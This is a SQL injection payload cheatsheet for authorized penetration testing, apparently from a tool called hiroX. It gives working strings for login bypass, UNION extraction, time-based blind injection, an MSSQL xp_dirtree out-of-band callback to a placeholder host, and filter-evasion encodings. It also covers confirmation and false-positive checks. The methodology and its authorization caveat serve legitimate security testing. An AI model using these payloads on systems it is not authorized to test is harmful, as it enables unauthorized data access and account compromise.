<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# SQL injection payload cheatsheet

## When to use

Use this when a parameter is likely concatenated into a SQL query: search boxes, filters, sort controls, report date ranges, item identifiers, login forms, and JSON APIs. Signals are a database error on a quote, a stable body or status difference between true and false conditions, or a repeatable delay from a time payload. Choose the fastest technique the response supports: UNION when rows are reflected, blind extraction only when nothing is returned.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| Numeric parameter | `1 AND 1=1-- -` vs `1 AND 1=2-- -` | repeatable true/false response delta |
| String parameter | `'` then `' OR '1'='1'-- -` | DB error or logic change |
| Sort or column name | `' ORDER BY 1-- -`, increase N | error at N+1 reveals column count |
| Search or listing | `' UNION SELECT NULL,...-- -` | extra rows or reflected marker |
| JSON or API body | quote and comment probes in each string field | error or boolean delta |
| Headers or cookies | time payload in `User-Agent`, `X-Forwarded-For`, `Referer` | delay or OOB callback |
| Stored or second order | store `victim'-- -`, then trigger profile or report | injection fires in a later query |

## Canary

Use a unique number such as 73918 in boolean and UNION probes, and a unique string token in a UNION column. Record a clean baseline body, status, and latency first. For timing claims, compare several requests: a control with `SLEEP(0)` and the real payload, with non-overlapping medians.

## Minimal payloads

| Goal | Payload |
|---|---|
| Error probe | `'`, `"`, `` ` ``, `')-- -` |
| Auth bypass | `' OR '1'='1'-- -` |
| Boolean pair | `1 AND 1=1` / `1 AND 1=2` |
| Column count | `' ORDER BY 5-- -`, increment until error |
| UNION shape | `' UNION SELECT NULL,NULL,NULL-- -` |
| Reflected marker | `' UNION SELECT 1,73918,3-- -` |
| MySQL time | `' AND SLEEP(5)-- -` |
| PostgreSQL time | `'; SELECT pg_sleep(5)-- -` |
| MSSQL time | `'; WAITFOR DELAY '0:0:5'-- -` |
| MSSQL OOB | `'; exec master..xp_dirtree '//x.<collab>/a'-- -` |

## Encoding and bypasses

- Whitespace: `%09`, `%0A`, `%0B`, `%0C`, `%0D`, `%A0`, or `/**/` between keywords.
- Case and comments: `SeLeCt`, `uNiOn`, MySQL versioned `/*!50000UNION*/`.
- No comma: `LIMIT 1 OFFSET 0`, `SUBSTR(x FROM 1 FOR 1)`, JOIN-based column padding.
- No equals: `LIKE`, `IN`, `BETWEEN`, `REGEXP`.
- Operators: `&&` for AND, `||` for OR.
- Encoding: single and double URL encoding (`%27`, `%2527`), hex literals, `CHAR()`.
- DBMS fingerprint: `version()`, `@@version`, `sqlite_version()`, or the native error string.
- Second order: store the payload benignly, then trigger the page that reuses it in a query.

## Confirmation

Show data only the database could supply, such as `version()`, `current_user`, or an authorized row, in the response or through an OOB callback with a unique token. A UNION dump is proven when the extracted value appears in the reflected column. Time-based claims need the control pair and repeated trials; one slow response is not injection.

## False positives and traps

- A generic 500 or WAF page for the quote while the boolean pair behaves identically on both sides.
- Network or endpoint latency mistaken for `SLEEP`; no control means no proof.
- Your quote reflected in an error string; that is output formatting, not query execution.
- A UNION with the wrong column count returns nothing and resembles "not vulnerable"; enumerate the count first.
- Body length shifts from caching, A/B tests, or rate limiting; compare two clean baselines.
- A stored payload whose second-order sink is never triggered is not a finding yet.

## Write-back

```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

Use `--class sqli` for this sheet. New endpoint: `hx op add --method GET --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class sqli --asset ...` then `hx report new --finding <F-ID>`.

Authorized, in-scope targets only. Keep the proof minimal, do not bulk-extract data, and redact cookies, tokens, and third-party PII from evidence.
